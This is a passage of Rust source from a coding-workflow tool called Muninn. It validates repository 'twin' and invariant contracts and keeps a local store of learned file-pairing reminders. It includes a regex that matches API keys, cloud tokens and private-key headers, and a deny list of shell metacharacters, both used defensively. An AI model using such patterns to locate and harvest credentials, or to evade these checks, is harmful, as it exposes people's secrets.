#![forbid(unsafe_code)]

use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::{Arc, LazyLock, Mutex};

use anyhow::{bail, ensure, Context, Result};
use globset::{Glob, GlobMatcher, GlobSet, GlobSetBuilder};
use muninn_polyglot::causal::{
    resolve_confined_workspace_file, CausalWorkspaceGraph, ExternalAntibodyNote, ExternalTwinNote,
};
use regex::Regex;
use serde::{Deserialize, Serialize};

pub const SHARED_CONTRACTS_REL_PATH: &str = ".muninn/contracts.toml";

/// Declarative twin coupling: modifying `anchor` requires inspecting or updating `sync` partners.
/// Pure topology data — NEVER executes shell commands.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct TwinContract {
    pub anchor: String,
    pub sync: Vec<String>,
    #[serde(
        default = "default_error_severity",
        skip_serializing_if = "is_default_error_severity"
    )]
    pub severity: String,
    pub reason: String,
}

fn is_default_error_severity(s: &str) -> bool {
    s == "error"
}

/// Declarative structural invariant evaluated purely in-memory by Muninn's Rust engine.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct InvariantContract {
    pub id: String,
    pub anchor: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub must_contain: Vec<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub must_not_contain: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub forbid_regex: Option<String>,
    #[serde(default = "default_error_severity")]
    pub severity: String,
    pub reason: String,
}

fn default_error_severity() -> String {
    "error".to_string()
}

/// Declarative reference to a standard allowlisted verifier target ID (e.g. `rust.test:muninn-cli:entry_points`).
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct VerifierRefContract {
    pub anchor: String,
    pub target: String,
    pub reason: String,
}

/// Repo-committable, zero-RCE, zero-timestamp, merge-conflict-free contract manifest (`.muninn/contracts.toml`).
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct SharedContractManifest {
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub twins: Vec<TwinContract>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub invariants: Vec<InvariantContract>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub verifiers: Vec<VerifierRefContract>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AntibodyCategory {
    BehavioralTrap,
    ForgottenTwin,
    WallHitThrash,
    HumanCorrection,
}

impl AntibodyCategory {
    pub fn as_str(&self) -> &'static str {
        match self {
            Self::BehavioralTrap => "behavioral_trap",
            Self::ForgottenTwin => "forgotten_twin",
            Self::WallHitThrash => "wall_hit_thrash",
            Self::HumanCorrection => "human_correction",
        }
    }
}

const LEARNING_REMINDER_THRESHOLD: usize = 2;
const MAX_LEARNING_CANDIDATES: usize = 64;
const MAX_OBSERVED_EDITS: usize = 8;
const MAX_EVIDENCE_PER_CANDIDATE: usize = 64;

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AntibodyOrigin {
    #[default]
    LegacyObservation,
    AutomaticObservation,
    ManualLocal,
}

/// Machine-local counterfactual antibody stored under `<git-dir>/muninn/private-immunity.json`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PrivateAntibody {
    pub id: String,
    pub category: AntibodyCategory,
    pub anchor_file: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub anchor_symbol: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub anchor_ast_hash: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub twin_partner: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub verifier_id: Option<String>,
    pub summary: String,
    pub hit_count: u32,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub confirmed_head: Option<String>,
    #[serde(default)]
    pub retired: bool,
    #[serde(default)]
    pub origin: AntibodyOrigin,
    #[serde(default, skip_serializing_if = "BTreeSet::is_empty")]
    support_failures: BTreeSet<String>,
    #[serde(default, skip_serializing_if = "BTreeSet::is_empty")]
    support_passes: BTreeSet<String>,
    #[serde(default, skip_serializing_if = "BTreeSet::is_empty")]
    counterexamples: BTreeSet<String>,
}

impl PrivateAntibody {
    pub fn origin(&self) -> AntibodyOrigin {
        // The previous local-twin and human-fix commands wrote these markers.
        if self.category == AntibodyCategory::HumanCorrection
            || self.verifier_id.as_deref() == Some("manual-contract")
        {
            AntibodyOrigin::ManualLocal
        } else {
            self.origin
        }
    }

    fn is_reminder(&self) -> bool {
        !self.retired
            && match self.origin() {
                AntibodyOrigin::ManualLocal => true,
                AntibodyOrigin::AutomaticObservation => {
                    self.support_passes
                        .len()
                        .saturating_sub(self.counterexamples.len())
                        >= LEARNING_REMINDER_THRESHOLD
                }
                AntibodyOrigin::LegacyObservation => false,
            }
    }

    pub fn context_label(&self) -> &'static str {
        match self.origin() {
            AntibodyOrigin::ManualLocal => "manual-local",
            AntibodyOrigin::AutomaticObservation if self.is_reminder() => "automatic-reminder",
            AntibodyOrigin::AutomaticObservation => "automatic-observation",
            AntibodyOrigin::LegacyObservation => "legacy-observation",
        }
    }

    fn context_summary(&self) -> String {
        if self.origin() == AntibodyOrigin::AutomaticObservation {
            format!(
                "{} ({} supporting transition(s), {} counterexample(s))",
                self.summary,
                self.support_passes.len(),
                self.counterexamples.len()
            )
        } else {
            redact_secrets(&self.summary)
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct LearningSnapshot {
    head: String,
    files: BTreeMap<String, String>,
}

impl LearningSnapshot {
    /// Only compare narrowly scoped edits with known bytes. Deleted files and directory
    /// targets lack the unchanged-file proof needed to infer a twin.
    pub fn capture(ws_root: &Path, head: &str, dirty_files: &[String]) -> Option<Self> {
        if dirty_files.is_empty() || dirty_files.len() > MAX_OBSERVED_EDITS {
            return None;
        }
        let mut files = BTreeMap::new();
        for path in dirty_files {
            let (rel, full) = resolve_confined_workspace_file(ws_root, path)?;
            if !is_learning_path(&rel) || fs::metadata(&full).ok()?.len() > 2 * 1024 * 1024 {
                return None;
            }
            let digest = blake3::hash(&fs::read(full).ok()?).to_hex().to_string();
            files.insert(rel, digest);
        }
        (files.len() == dirty_files.len()).then(|| Self {
            head: head.to_string(),
            files,
        })
    }

    fn fingerprint(&self) -> String {
        // Stable across processes, path order, worktrees and rebases of identical edits.
        let mut hasher = blake3::Hasher::new();
        for (path, digest) in &self.files {
            hasher.update(path.as_bytes());
            hasher.update(&[0]);
            hasher.update(digest.as_bytes());
        }
        hasher.finalize().to_hex().to_string()
    }
}

fn is_learning_path(path: &str) -> bool {
    validate_safe_rel_glob_or_path(path).is_ok()
        && !path.contains(['*', '?', '[', ']', '{', '}'])
        && !contains_secret_like_token(path)
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct PendingObservation {
    verifier_id: String,
    worktree: String,
    snapshot: LearningSnapshot,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct PrivateImmunityStore {
    #[serde(default)]
    pub last_reconciled_head: Option<String>,
    #[serde(default)]
    pub antibodies: Vec<PrivateAntibody>,
    // Old pending_failures are intentionally not read. They contain no content proof.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pending_observations: Vec<PendingObservation>,
}

#[derive(Debug, Default)]
pub struct ObservationChange {
    pub reminder: Option<String>,
    pub demoted_ids: Vec<String>,
}

#[derive(Debug, Serialize)]
pub struct LearningCandidate<'a> {
    pub id: &'a str,
    pub anchor: &'a str,
    pub partner: &'a str,
    pub source: AntibodyOrigin,
    pub stage: &'static str,
    pub supporting_checks: usize,
    pub counterexamples: usize,
    pub confirmation_required: bool,
    pub impact: &'static str,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ContractFinding {
    pub kind: String, // "twin_missing" | "invariant_violation"
    pub severity: String,
    pub id: String,
    pub file: String,
    pub message: String,
}

pub fn redact_secrets(input: &str) -> String {
    static SECRET_RE: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(
            r"(?i)(?:sk-[A-Za-z0-9_-]{16,}|gh[pousr]_[A-Za-z0-9]{20,}|AKIA[0-9A-Z]{16}|Bearer\s+[A-Za-z0-9._\-]{16,}|AIza[0-9A-Za-z_\-]{30,}|-----BEGIN [A-Z ]*PRIVATE KEY-----)",
        )
        .unwrap()
    });
    SECRET_RE.replace_all(input, "[REDACTED]").into_owned()
}

pub fn contains_secret_like_token(input: &str) -> bool {
    redact_secrets(input) != input
}

fn validate_safe_rel_glob_or_path(p: &str) -> Result<String> {
    let norm = p.trim().replace('\\', "/");
    ensure!(!norm.is_empty(), "Contract path/anchor cannot be empty");
    ensure!(
        !norm.starts_with('/') && !norm.contains("..") && !norm.contains(':'),
        "Contract path `{norm}` must be workspace-relative without `..` or drive prefixes"
    );
    ensure!(
        !norm.chars().any(|c| matches!(
            c,
            '`' | '$' | ';' | '|' | '&' | '<' | '>' | '\n' | '\r' | '\0'
        )),
        "Contract path `{norm}` contains forbidden control or shell characters"
    );
    Ok(norm)
}

fn validate_verifier_target_id(target: &str) -> Result<String> {
    let trimmed = target.trim();
    ensure!(
        !trimmed.is_empty() && trimmed.len() <= 160,
        "Verifier target ID must be 1..=160 chars"
    );
    ensure!(
        !trimmed.contains("..") && !trimmed.starts_with('/'),
        "Verifier target ID `{trimmed}` must not traverse paths"
    );
    ensure!(
        trimmed.chars().all(|c| {
            c.is_ascii_alphanumeric()
                || matches!(
                    c,
                    '_' | '-' | '.' | ':' | '/' | ',' | '[' | ']' | '(' | ')' | '+' | '@'
                )
        }),
        "Verifier target ID `{trimmed}` must be a declarative identifier, never a shell command"
    );
    Ok(trimmed.to_string())
}

pub fn format_short_verifier_label(verifier_id: &str) -> String {
    if verifier_id.len() <= 72 && !verifier_id.contains(',') {
        return verifier_id.to_string();
    }
    let parts: Vec<&str> = verifier_id.splitn(3, ':').collect();
    if parts.len() == 3 {
        let items: Vec<&str> = parts[2].split(',').filter(|s| !s.is_empty()).collect();
        if items.len() > 1 {
            let first_base = items[0].rsplit('/').next().unwrap_or(items[0]);
            return format!(
                "{}:{} ({} + {} more tests)",
                parts[0],
                parts[1],
                first_base,
                items.len() - 1
            );
        }
    }
    truncate_one_line(verifier_id, 72)
}

fn verifier_episode_matches(failed_id: &str, passing_id: &str) -> bool {
    if failed_id == passing_id {
        return true;
    }
    // Handle per-file test runner ID expansion (`node.tsx:.:a.test.ts` -> `node.tsx:.:a.test.ts,b.test.ts`)
    let f_parts: Vec<&str> = failed_id.splitn(3, ':').collect();
    let p_parts: Vec<&str> = passing_id.splitn(3, ':').collect();
    if f_parts.len() == 3
        && p_parts.len() == 3
        && f_parts[0] == p_parts[0]
        && f_parts[1] == p_parts[1]
    {
        let p_set: BTreeSet<&str> = p_parts[2].split(',').filter(|s| !s.is_empty()).collect();
        let f_items: Vec<&str> = f_parts[2].split(',').filter(|s| !s.is_empty()).collect();
        return !f_items.is_empty() && f_items.iter().all(|item| p_set.contains(item));
    }
    false
}

impl SharedContractManifest {
    pub fn path(ws_root: &Path) -> PathBuf {
        ws_root.join(SHARED_CONTRACTS_REL_PATH)
    }

    pub fn load(ws_root: &Path) -> Result<Self> {
        let dir = ws_root.join(".muninn");
        if let Ok(dm) = fs::symlink_metadata(&dir) {
            ensure!(
                !dm.file_type().is_symlink(),
                "Refusing symlinked `.muninn` directory"
            );
        }
        let p = Self::path(ws_root);
        let Ok(pm) = fs::symlink_metadata(&p) else {
            return Ok(Self::default());
        };
        ensure!(
            pm.is_file() && !pm.file_type().is_symlink(),
            "Refusing non-regular or symlinked `.muninn/contracts.toml`"
        );
        if let (Ok(croot), Ok(cfile)) = (fs::canonicalize(ws_root), fs::canonicalize(&p)) {
            ensure!(
                cfile.starts_with(&croot),
                "`.muninn/contracts.toml` escapes workspace root"
            );
        }
        let raw =
            fs::read_to_string(&p).with_context(|| format!("failed reading {}", p.display()))?;
        Self::parse_and_validate(&raw)
    }

    pub fn parse_and_validate(raw_toml: &str) -> Result<Self> {
        let mut parsed: Self = toml::from_str(raw_toml)
            .context("invalid `.muninn/contracts.toml` (only declarative twins, invariants, and verifiers are permitted)")?;
        parsed.canonicalize_and_validate()?;
        Ok(parsed)
    }

    pub fn canonicalize_and_validate(&mut self) -> Result<()> {
        for tw in &mut self.twins {
            tw.anchor = validate_safe_rel_glob_or_path(&tw.anchor)?;
            ensure!(
                !tw.sync.is_empty(),
                "Twin contract for `{}` must list at least one sync partner",
                tw.anchor
            );
            let mut clean_sync = BTreeSet::new();
            for s in &tw.sync {
                let ns = validate_safe_rel_glob_or_path(s)?;
                if ns != tw.anchor {
                    clean_sync.insert(ns);
                }
            }
            ensure!(
                !clean_sync.is_empty(),
                "Twin contract for `{}` cannot only sync with itself",
                tw.anchor
            );
            tw.sync = clean_sync.into_iter().collect();
            ensure!(
                !contains_secret_like_token(&tw.reason),
                "Contract reason contains a credential-like token"
            );
            tw.reason = tw.reason.split_whitespace().collect::<Vec<_>>().join(" ");
        }

        for inv in &mut self.invariants {
            inv.id = inv.id.trim().to_ascii_lowercase();
            ensure!(
                !inv.id.is_empty()
                    && inv
                        .id
                        .chars()
                        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.')),
                "Invalid invariant ID `{}`",
                inv.id
            );
            inv.anchor = validate_safe_rel_glob_or_path(&inv.anchor)?;
            ensure!(
                !inv.must_contain.is_empty()
                    || !inv.must_not_contain.is_empty()
                    || inv.forbid_regex.is_some(),
                "Invariant `{}` must specify at least one structural check",
                inv.id
            );
            if let Some(rx) = &inv.forbid_regex {
                Regex::new(rx)
                    .with_context(|| format!("Invalid forbid_regex in invariant `{}`", inv.id))?;
            }
            ensure!(
                !contains_secret_like_token(&inv.reason),
                "Invariant reason contains a credential-like token"
            );
            inv.reason = inv.reason.split_whitespace().collect::<Vec<_>>().join(" ");
        }

        for vr in &mut self.verifiers {
            vr.anchor = validate_safe_rel_glob_or_path(&vr.anchor)?;
            vr.target = validate_verifier_target_id(&vr.target)?;
            ensure!(
                !contains_secret_like_token(&vr.reason),
                "Verifier reason contains a credential-like token"
            );
            vr.reason = vr.reason.split_whitespace().collect::<Vec<_>>().join(" ");
        }

        // Stateless canonical ordering for 0-merge-conflict Git diffs
        self.twins.sort();
        self.twins
            .dedup_by(|a, b| a.anchor == b.anchor && a.sync == b.sync);
        self.invariants.sort();
        self.invariants
            .dedup_by(|a, b| a.id == b.id && a.anchor == b.anchor);
        self.verifiers.sort();
        self.verifiers
            .dedup_by(|a, b| a.anchor == b.anchor && a.target == b.target);
        Ok(())
    }

    pub fn to_canonical_toml(&mut self) -> Result<String> {
        self.canonicalize_and_validate()?;
        let header = "# Declarative Muninn causal contracts (pure data, zero shell execution, sorted for conflict-free merges)\n\n";
        let body = toml::to_string_pretty(self)?;
        Ok(format!("{header}{body}"))
    }

    pub fn save(&mut self, ws_root: &Path) -> Result<PathBuf> {
        let rendered = self.to_canonical_toml()?;
        let canon_root =
            fs::canonicalize(ws_root).context("failed canonicalizing workspace root")?;
        let dir = ws_root.join(".muninn");
        if let Ok(dm) = fs::symlink_metadata(&dir) {
            ensure!(
                dm.is_dir() && !dm.file_type().is_symlink(),
                "Refusing symlinked `.muninn` directory"
            );
        } else {
            fs::create_dir_all(&dir)?;
        }
        let canon_dir = fs::canonicalize(&dir)?;
        ensure!(
            canon_dir.starts_with(&canon_root),
            "`.muninn` directory escapes workspace root"
        );
        let path = Self::path(ws_root);
        if let Ok(pm) = fs::symlink_metadata(&path) {
            ensure!(
                !pm.file_type().is_symlink(),
                "Refusing symlinked `.muninn/contracts.toml`"
            );
        }
        let tmp = dir.join(format!("contracts.toml.tmp.{}", std::process::id()));
        if let Ok(tm) = fs::symlink_metadata(&tmp) {
            ensure!(
                !tm.file_type().is_symlink(),
                "Refusing symlinked temp contract file"
            );
        }
        fs::write(&tmp, rendered.as_bytes())?;
        if fs::rename(&tmp, &path).is_err() {
            let _ = fs::remove_file(&path);
            fs::rename(&tmp, &path)?;
        }
        Ok(path)
    }

    pub fn upsert_twin(&mut self, anchor: &str, sync_partner: &str, reason: &str) -> Result<()> {
        let clean_anchor = validate_safe_rel_glob_or_path(anchor)?;
        let clean_sync = validate_safe_rel_glob_or_path(sync_partner)?;
        if clean_anchor == clean_sync {
            bail!("Anchor and sync partner must be distinct files");
        }
        ensure!(
            !contains_secret_like_token(&clean_anchor) && !contains_secret_like_token(&clean_sync),
            "Twin paths cannot contain credential-like text"
        );
        if self.twins.iter().any(|rule| {
            (rule.anchor == clean_anchor && rule.sync.contains(&clean_sync))
                || (rule.anchor == clean_sync && rule.sync.contains(&clean_anchor))
        }) {
            return Ok(());
        }
        self.twins.push(TwinContract {
            anchor: clean_anchor,
            sync: vec![clean_sync],
            severity: default_error_severity(),
            reason: redact_secrets(reason),
        });
        self.canonicalize_and_validate()
    }
}

impl PrivateImmunityStore {
    pub fn path(git_dir: &Path) -> PathBuf {
        git_dir.join("muninn").join("private-immunity.json")
    }

    pub fn load(git_dir: &Path) -> Self {
        let p = Self::path(git_dir);
        fs::read(&p)
            .ok()
            .and_then(|b| serde_json::from_slice(&b).ok())
            .unwrap_or_default()
    }

    pub fn load_shared(common_git_dir: &Path, worktree_git_dir: &Path) -> Self {
        let primary = Self::path(common_git_dir);
        if let Ok(bytes) = fs::read(&primary) {
            if let Ok(parsed) = serde_json::from_slice(&bytes) {
                return parsed;
            }
        }
        Self::load(worktree_git_dir)
    }

    pub fn save(&self, git_dir: &Path) -> Result<()> {
        let p = Self::path(git_dir);
        if let Some(parent) = p.parent() {
            fs::create_dir_all(parent)?;
        }
        let tmp = p.with_extension(format!("json.tmp.{}", std::process::id()));
        let bytes = serde_json::to_vec_pretty(self)?;
        fs::write(&tmp, bytes)?;
        if fs::rename(&tmp, &p).is_err() {
            let _ = fs::remove_file(&p);
            fs::rename(&tmp, &p)?;
        }
        Ok(())
    }

    /// Detect refactors that retired a local observation. A Git commit does not
    /// give an observation either independent evidence or permission to be shared.
    pub fn reconcile_with_graph(
        &mut self,
        graph: &CausalWorkspaceGraph,
        ws_root: &Path,
        current_head: Option<&str>,
    ) -> bool {
        let mut changed = false;
        let head_advanced =
            current_head.is_some() && current_head != self.last_reconciled_head.as_deref();

        for ab in &mut self.antibodies {
            let origin = ab.origin();
            if ab.origin != origin {
                ab.origin = origin;
                changed = true;
            }
            let file_exists = graph.files.contains_key(&ab.anchor_file)
                || ws_root.join(&ab.anchor_file).is_file();
            if !file_exists {
                if !ab.retired {
                    ab.retired = true;
                    changed = true;
                }
                continue;
            }
            if let Some(partner) = ab
                .twin_partner
                .as_ref()
                .filter(|_| ab.origin() != AntibodyOrigin::ManualLocal)
            {
                let missing =
                    !graph.files.contains_key(partner) && !ws_root.join(partner).is_file();
                if ab.retired != missing {
                    ab.retired = missing;
                    changed = true;
                }
                if missing {
                    continue;
                }
            }
            if let Some(sym_name) = &ab.anchor_symbol {
                if let Some(fnode) = graph.files.get(&ab.anchor_file) {
                    let sym_opt = fnode.symbols.iter().find(|s| &s.name == sym_name);
                    match sym_opt {
                        None => {
                            // Never retire an antibody while its anchor file currently has a mid-edit syntax error!
                            let transient_syntax_break = !fnode.syntax_ok;
                            if !transient_syntax_break && !ab.retired {
                                ab.retired = true;
                                changed = true;
                            }
                            continue;
                        }
                        Some(sym) => {
                            if ab.retired {
                                ab.retired = false;
                                changed = true;
                            }
                            if head_advanced && ab.anchor_ast_hash.as_ref() != Some(&sym.ast_hash) {
                                ab.anchor_ast_hash = Some(sym.ast_hash.clone());
                                changed = true;
                            }
                        }
                    }
                }
            }
        }

        if head_advanced {
            self.last_reconciled_head = current_head.map(str::to_string);
            changed = true;
        }
        changed
    }

    /// An exact, real pass can support a narrow red-to-green transition or contradict
    /// an existing learned twin. Cache hits and infrastructure failures must bypass this.
    pub fn observe_verifier(
        &mut self,
        verifier_id: &str,
        worktree: &str,
        snapshot: Option<&LearningSnapshot>,
        passed: bool,
    ) -> Option<ObservationChange> {
        let mut changed = false;
        let mut previous = None;
        self.pending_observations.retain(|episode| {
            let overlaps = episode.worktree == worktree
                && (verifier_episode_matches(&episode.verifier_id, verifier_id)
                    || verifier_episode_matches(verifier_id, &episode.verifier_id));
            if overlaps {
                if episode.verifier_id == verifier_id {
                    previous = Some(episode.snapshot.clone());
                }
                changed = true;
            }
            !overlaps
        });

        let snapshot = match snapshot {
            Some(snapshot)
                if validate_verifier_target_id(verifier_id).is_ok()
                    && !contains_secret_like_token(verifier_id) =>
            {
                snapshot
            }
            _ => return changed.then(ObservationChange::default),
        };
        if !passed {
            if self.pending_observations.len() >= 24 {
                self.pending_observations.remove(0);
            }
            self.pending_observations.push(PendingObservation {
                verifier_id: verifier_id.to_string(),
                worktree: worktree.to_string(),
                snapshot: snapshot.clone(),
            });
            return Some(ObservationChange::default());
        }

        let pass_id = snapshot.fingerprint();
        let mut result = ObservationChange::default();
        if snapshot.files.len() == 1 {
            let modified = snapshot.files.keys().next()?;
            for antibody in &mut self.antibodies {
                if antibody.retired
                    || antibody.origin() != AntibodyOrigin::AutomaticObservation
                    || antibody.verifier_id.as_deref() != Some(verifier_id)
                    || (antibody.anchor_file != *modified
                        && antibody.twin_partner.as_ref() != Some(modified))
                {
                    continue;
                }
                let was_reminder = antibody.is_reminder();
                if antibody.counterexamples.len() < MAX_EVIDENCE_PER_CANDIDATE
                    && antibody.counterexamples.insert(pass_id.clone())
                {
                    changed = true;
                    if was_reminder && !antibody.is_reminder() {
                        result.demoted_ids.push(antibody.id.clone());
                    }
                }
            }
            return changed.then_some(result);
        }

        let Some(failure) = previous.filter(|failure| failure.head == snapshot.head) else {
            return changed.then_some(result);
        };
        if failure.files == snapshot.files
            || !failure
                .files
                .keys()
                .all(|path| snapshot.files.contains_key(path))
        {
            return changed.then_some(result);
        }
        let isolated_transition = failure.files.len() == 1
            && snapshot.files.len() == 2
            && failure
                .files
                .iter()
                .all(|(path, digest)| snapshot.files.get(path) == Some(digest));
        let fail_id = failure.fingerprint();
        let mut paths = snapshot.files.keys();
        while let Some(anchor) = paths.next() {
            for partner in paths.clone() {
                if let Some(antibody) = self.observed_twin(anchor, partner, verifier_id) {
                    if isolated_transition
                        && antibody.support_passes.len() < MAX_EVIDENCE_PER_CANDIDATE
                        && !antibody.support_passes.contains(&pass_id)
                        && antibody.support_failures.insert(fail_id.clone())
                    {
                        let was_reminder = antibody.is_reminder();
                        antibody.support_passes.insert(pass_id.clone());
                        antibody.hit_count = antibody.support_passes.len() as u32;
                        if !was_reminder && antibody.is_reminder() {
                            result.reminder = Some(format!(
                                "Consider checking both files. {}",
                                antibody.context_summary()
                            ));
                        }
                    }
                }
            }
        }
        Some(result)
    }

    fn observed_twin(
        &mut self,
        anchor: &str,
        partner: &str,
        verifier_id: &str,
    ) -> Option<&mut PrivateAntibody> {
        let id_seed = format!("observed-twin\0{anchor}\0{partner}\0{verifier_id}");
        let id = blake3::hash(id_seed.as_bytes()).to_hex().as_str()[..12].to_string();
        if let Some(index) = self
            .antibodies
            .iter()
            .position(|antibody| antibody.id == id)
        {
            return self.antibodies.get_mut(index);
        }
        if self
            .antibodies
            .iter()
            .filter(|a| a.origin() == AntibodyOrigin::AutomaticObservation)
            .count()
            >= MAX_LEARNING_CANDIDATES
        {
            // A co-edit observation without independent evidence can make room for a new one.
            let evictable = self.antibodies.iter().position(|a| {
                a.origin() == AntibodyOrigin::AutomaticObservation
                    && a.support_passes.is_empty()
                    && a.counterexamples.is_empty()
            })?;
            self.antibodies.remove(evictable);
        }
        let label = format_short_verifier_label(verifier_id);
        self.antibodies.push(PrivateAntibody {
            id: id.clone(),
            category: AntibodyCategory::ForgottenTwin,
            anchor_file: anchor.to_owned(),
            anchor_symbol: None,
            anchor_ast_hash: None,
            twin_partner: Some(partner.to_owned()),
            verifier_id: Some(verifier_id.to_string()),
            summary: format!(
                "`{label}` recovered while `{anchor}` and `{partner}` were both edited"
            ),
            hit_count: 0,
            confirmed_head: None,
            retired: false,
            origin: AntibodyOrigin::AutomaticObservation,
            support_failures: BTreeSet::new(),
            support_passes: BTreeSet::new(),
            counterexamples: BTreeSet::new(),
        });
        self.antibodies.last_mut()
    }

    pub fn record_manual_twin(&mut self, anchor: &str, partner: &str, reason: &str) -> Result<()> {
        let anchor = validate_safe_rel_glob_or_path(anchor)?;
        let partner = validate_safe_rel_glob_or_path(partner)?;
        ensure!(
            anchor != partner && is_learning_path(&anchor) && is_learning_path(&partner),
            "Local twin paths must be distinct literal paths without secret-like text"
        );
        let id_seed = format!("manual-twin\0{anchor}\0{partner}");
        let id = blake3::hash(id_seed.as_bytes()).to_hex().as_str()[..12].to_string();
        let summary = redact_secrets(reason);
        if let Some(existing) = self.antibodies.iter_mut().find(|antibody| {
            antibody.origin() == AntibodyOrigin::ManualLocal
                && antibody.anchor_file == anchor
                && antibody.twin_partner.as_deref() == Some(&partner)
        }) {
            existing.summary = summary;
            existing.origin = AntibodyOrigin::ManualLocal;
            existing.retired = false;
        } else {
            self.antibodies.push(PrivateAntibody {
                id,
                category: AntibodyCategory::ForgottenTwin,
                anchor_file: anchor,
                anchor_symbol: None,
                anchor_ast_hash: None,
                twin_partner: Some(partner),
                verifier_id: None,
                summary,
                hit_count: 1,
                confirmed_head: None,
                retired: false,
                origin: AntibodyOrigin::ManualLocal,
                support_failures: BTreeSet::new(),
                support_passes: BTreeSet::new(),
                counterexamples: BTreeSet::new(),
            });
        }
        Ok(())
    }

    pub fn record_human_correction(
        &mut self,
        rel_path: &str,
        note: &str,
        graph: &CausalWorkspaceGraph,
    ) -> PrivateAntibody {
        let (anchor_symbol, anchor_ast_hash) = graph
            .files
            .get(rel_path)
            .and_then(|f| f.symbols.iter().find(|s| !s.is_test))
            .map(|s| (Some(s.name.clone()), Some(s.ast_hash.clone())))
            .unwrap_or((None, None));
        let id_seed = format!(
            "human:{rel_path}:{}",
            anchor_symbol.as_deref().unwrap_or("")
        );
        let id = blake3::hash(id_seed.as_bytes()).to_hex().as_str()[..12].to_string();
        let summary = redact_secrets(&format!(
            "Human manually corrected AI output in `{rel_path}`: {}",
            truncate_one_line(note, 100)
        ));
        if let Some(existing) = self.antibodies.iter_mut().find(|a| a.id == id) {
            existing.hit_count += 1;
            existing.retired = false;
            existing.summary = summary;
            existing.anchor_ast_hash = anchor_ast_hash;
            return existing.clone();
        }
        let ab = PrivateAntibody {
            id,
            category: AntibodyCategory::HumanCorrection,
            anchor_file: rel_path.to_string(),
            anchor_symbol,
            anchor_ast_hash,
            twin_partner: None,
            verifier_id: None,
            summary,
            hit_count: 1,
            confirmed_head: None,
            retired: false,
            origin: AntibodyOrigin::ManualLocal,
            support_failures: BTreeSet::new(),
            support_passes: BTreeSet::new(),
            counterexamples: BTreeSet::new(),
        };
        self.antibodies.push(ab.clone());
        ab
    }

    pub fn learning_candidates<'a>(
        &'a self,
        shared: &SharedContractManifest,
    ) -> Vec<LearningCandidate<'a>> {
        let mut candidates: Vec<_> = self
            .antibodies
            .iter()
            .filter_map(|ab| {
                let partner = ab.twin_partner.as_deref()?;
                if ab.retired || !is_learning_path(&ab.anchor_file) || !is_learning_path(partner) {
                    return None;
                }
                let already_shared = shared.twins.iter().any(|rule| {
                    (rule.anchor == ab.anchor_file && rule.sync.iter().any(|p| p == partner))
                        || (rule.anchor == partner && rule.sync.contains(&ab.anchor_file))
                });
                Some(LearningCandidate {
                    id: &ab.id,
                    anchor: &ab.anchor_file,
                    partner,
                    source: ab.origin(),
                    stage: ab.context_label(),
                    supporting_checks: ab.support_passes.len(),
                    counterexamples: ab.counterexamples.len(),
                    confirmation_required: !already_shared,
                    impact: if already_shared {
                        "Existing shared rule applies"
                    } else if ab.origin() == AntibodyOrigin::ManualLocal {
                        "Existing manual reminder stays local until the pair is selected for sharing"
                    } else {
                        "An explicit shared twin would require editing both files together"
                    },
                })
            })
            .collect();
        candidates.sort_by_key(|candidate| (candidate.anchor, candidate.partner, candidate.id));
        candidates
    }
}

fn clean_rel_norm(s: &str) -> String {
    let norm = s.trim().replace('\\', "/");
    norm.strip_prefix("./").unwrap_or(&norm).to_string()
}

pub fn anchor_matches_any_path(anchor: &str, paths: &[String]) -> bool {
    let clean_anchor = clean_rel_norm(anchor);
    if clean_anchor.is_empty() {
        return false;
    }
    if is_literal_glob_pattern(&clean_anchor) {
        return paths.iter().any(|p| clean_rel_norm(p) == clean_anchor);
    }
    let Some(matcher) = cached_glob_matcher(&clean_anchor) else {
        return false;
    };
    paths
        .iter()
        .map(|p| clean_rel_norm(p))
        .any(|p| !p.is_empty() && matcher.is_match(&p))
}

/// Load `.muninn/contracts.toml` without ever swallowing validation/symlink/parse failures!
/// (`SharedContractManifest::load` already returns `Ok(default)` when `.muninn/contracts.toml` is absent.)
pub fn load_shared_contracts_checked(
    ws_root: &Path,
) -> (SharedContractManifest, Option<ContractFinding>) {
    match SharedContractManifest::load(ws_root) {
        Ok(m) => (m, None),
        Err(e) => (
            SharedContractManifest::default(),
            Some(ContractFinding {
                kind: "contract_manifest_invalid".to_string(),
                severity: "error".to_string(),
                id: "contracts.toml".to_string(),
                file: ".muninn/contracts.toml".to_string(),
                message: format!("Invalid `.muninn/contracts.toml`: {e:#}"),
            }),
        ),
    }
}

impl TwinContract {
    /// Both the verifier and post-edit advice use the same direction and glob rules.
